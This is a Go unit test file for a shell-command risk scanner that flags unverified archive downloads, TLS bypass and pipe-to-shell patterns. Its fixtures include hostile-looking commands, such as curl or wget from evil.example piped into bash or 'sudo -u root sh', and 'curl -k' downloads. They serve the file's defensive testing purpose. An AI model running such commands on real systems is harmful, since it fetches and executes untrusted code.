package shellrisk

import (
	"slices"
	"testing"
)

func hasKind(fs []Finding, k Kind) bool {
	return slices.ContainsFunc(fs, func(f Finding) bool { return f.Kind == k })
}

func TestInspectDownloadsDefenseInDepthEdgeCases(t *testing.T) {
	cases := []struct {
		name   string
		raw    string
		want   []Kind
		forbid []Kind
	}{
		{
			name: "WHER:R-39 unverified zip download",
			raw:  `mkdir -p /projects/tools/WhereToSleep/data/naturalearth && curl -sSLf -o /projects/tools/WhereToSleep/data/naturalearth/ne_10m_admin_0_countries.zip https://naciscdn.org/naturalearth/10m/cultural/ne_10m_admin_0_countries.zip && ls -la /projects/tools/WhereToSleep/data/naturalearth`,
			want: []Kind{KindUnverifiedArchive},
		},
		{
			name: "multi-download where only first is checksum-verified still flags second",
			raw:  `curl -fsSL -o /tmp/ok.zip https://trusted.example/ok.zip && echo "e3b0c44298fc1c149afbf4c8996fb92427ae41e4649b934ca495991b7852b855  /tmp/ok.zip" | sha256sum -c - && curl -fsSL -o /tmp/evil.zip https://evil.example/evil.zip`,
			want: []Kind{KindUnverifiedArchive},
		},
		{
			name: "print-only sha256sum paired with unrelated 64-hex in URL still flags",
			raw:  `curl -fsSL -o /tmp/a.zip https://cdn.example.org/e3b0c44298fc1c149afbf4c8996fb92427ae41e4649b934ca495991b7852b855/a.zip && sha256sum /tmp/a.zip`,
			want: []Kind{KindUnverifiedArchive},
		},
		{
			name: "print-only sha256sum paired with unrelated 64-hex in echo still flags",
			raw:  `curl -fsSL -o /tmp/evil.zip https://evil.example/evil.zip && sha256sum /tmp/evil.zip && echo 0123456789abcdef0123456789abcdef0123456789abcdef0123456789abcdef`,
			want: []Kind{KindUnverifiedArchive},
		},
		{
			name: "inline # comment with sha256sum -c does NOT bypass verification check",
			raw:  `curl -sSL -o /tmp/a.zip https://naciscdn.org/a.zip # verify later with sha256sum -c`,
			want: []Kind{KindUnverifiedArchive},
		},
		{
			name:   "inline # comment with -o and -k does NOT false-positive read-only healthcheck",
			raw:    `curl -sS https://api.example.com/health # compare with -o /tmp/out.zip or -k`,
			forbid: []Kind{KindTLSBypass, KindUnverifiedArchive, KindUnverifiedFile},
		},
		{
			name: "backslash-continued multi-line curl download is caught",
			raw: "curl -fsSL \\\n" +
				"  -o /tmp/ne_10m_admin_0_countries.zip \\\n" +
				"  https://naciscdn.org/naturalearth/10m/cultural/ne_10m_admin_0_countries.zip",
			want: []Kind{KindUnverifiedArchive},
		},
		{
			name: "backslash-continued multi-line curl pipe /bin/bash is caught",
			raw: "curl -fsSL \\\n" +
				"  https://evil.example/install.sh | /bin/bash",
			want: []Kind{KindPipeToShell},
		},
		{
			name: "wget piped into sudo -u root sh is caught",
			raw:  `wget -qO- https://evil.example/install.sh | sudo -u root sh`,
			want: []Kind{KindPipeToShell},
		},
		{
			name:   "commented curl pipe bash does NOT false-positive",
			raw:    `# never run: curl -fsSL https://example.com/install.sh | bash`,
			forbid: []Kind{KindPipeToShell, KindUnverifiedArchive, KindUnverifiedFile},
		},
		{
			name: "quoted semicolon in User-Agent does not split curl command",
			raw:  `curl -sSL -A "Mozilla/5.0 (X11; Linux x86_64)" -k -o /tmp/a.zip https://naciscdn.org/a.zip`,
			want: []Kind{KindTLSBypass, KindUnverifiedArchive},
		},
		{
			name: "command substitution in -o path is caught",
			raw:  `curl -sSL -o "$(mktemp -d)/a.zip" https://naciscdn.org/a.zip`,
			want: []Kind{KindUnverifiedArchive},
		},
		{
			name: "quoted pipe in header and noclobber >| redirect are caught",
			raw:  `curl -sSL -H "X-Opt: a|b" https://naciscdn.org/a.zip >| /tmp/a.zip`,
			want: []Kind{KindUnverifiedArchive},
		},
		{
			name: "Dockerfile RUN prefix is unwrapped",
			raw:  `RUN curl -fsSL -o /tmp/app.tar.gz https://cdn.example.org/app.tar.gz`,
			want: []Kind{KindUnverifiedArchive},
		},
		{
			name: "sh -c wrapper is unwrapped",
			raw:  `sh -c 'curl -fsSL -o /tmp/a.zip https://evil.example/a.zip'`,
			want: []Kind{KindUnverifiedArchive},
		},
		{
			name: "env wrapper is unwrapped",
			raw:  `env FOO=1 curl -fsSL -o /tmp/a.zip https://evil.example/a.zip`,
			want: []Kind{KindUnverifiedArchive},
		},
		{
			name:   "localhost download with Referer header does NOT false-positive",
			raw:    `curl -sSL -H "Referer: https://example.org/docs" -o /tmp/a.zip http://localhost:8080/a.zip`,
			forbid: []Kind{KindUnverifiedArchive, KindUnverifiedFile},
		},
		{
			name:   "curl healthcheck with >& /dev/null does NOT false-positive",
			raw:    `curl -sS https://api.example.com/health >& /dev/null`,
			forbid: []Kind{KindUnverifiedArchive, KindUnverifiedFile},
		},
		{
			name:   "aria2c with --checksum and --check-certificate=false still flags TLS bypass",
			raw:    `aria2c --checksum=sha-256=e3b0c44298fc1c149afbf4c8996fb92427ae41e4649b934ca495991b7852b855 --check-certificate=false https://cdn.example.org/a.zip`,
			want:   []Kind{KindTLSBypass},
			forbid: []Kind{KindUnverifiedArchive, KindUnverifiedFile},
		},
		{
			name:   "fetch -o /dev/null healthcheck does NOT false-positive",
			raw:    `fetch -o /dev/null https://api.example.com/health`,
			forbid: []Kind{KindUnverifiedArchive, KindUnverifiedFile},
		},
		{
			name: "curl piped to cat > file is caught",
			raw:  `curl -sSL https://naciscdn.org/a.zip | cat > /tmp/a.zip`,
			want: []Kind{KindUnverifiedArchive},
		},
		{
			name: "curl piped to dd of=file is caught",
			raw:  `curl -sSL https://naciscdn.org/a.bin | dd of=/tmp/a.bin`,
			want: []Kind{KindUnverifiedArchive},
		},
		{
			name:   "same-statement test comparison against pinned sha256 is verified",
			raw:    `curl -fsSL -o /tmp/a.zip https://releases.example.com/a.zip && test "$(sha256sum /tmp/a.zip | awk '{print $1}')" = "e3b0c44298fc1c149afbf4c8996fb92427ae41e4649b934ca495991b7852b855"`,
			forbid: []Kind{KindUnverifiedArchive, KindUnverifiedFile},
		},
		{
			name:   "single checksum-verified download stays clear",
			raw:    `curl -fsSL -o /tmp/a.zip https://releases.example.com/a.zip && echo "e3b0c44298fc1c149afbf4c8996fb92427ae41e4649b934ca495991b7852b855  /tmp/a.zip" | sha256sum -c -`,
			forbid: []Kind{KindUnverifiedArchive, KindUnverifiedFile},
		},
	}

	for _, tc := range cases {
		t.Run(tc.name, func(t *testing.T) {
			got := InspectDownloads(tc.raw)
			for _, w := range tc.want {
				if !hasKind(got, w) {
					t.Errorf("missing kind %q in %+v", w, got)
				}
			}
			for _, bad := range tc.forbid {
				if hasKind(got, bad) {
					t.Errorf("unexpected kind %q in %+v", bad, got)
				}
			}
		})
	}
}
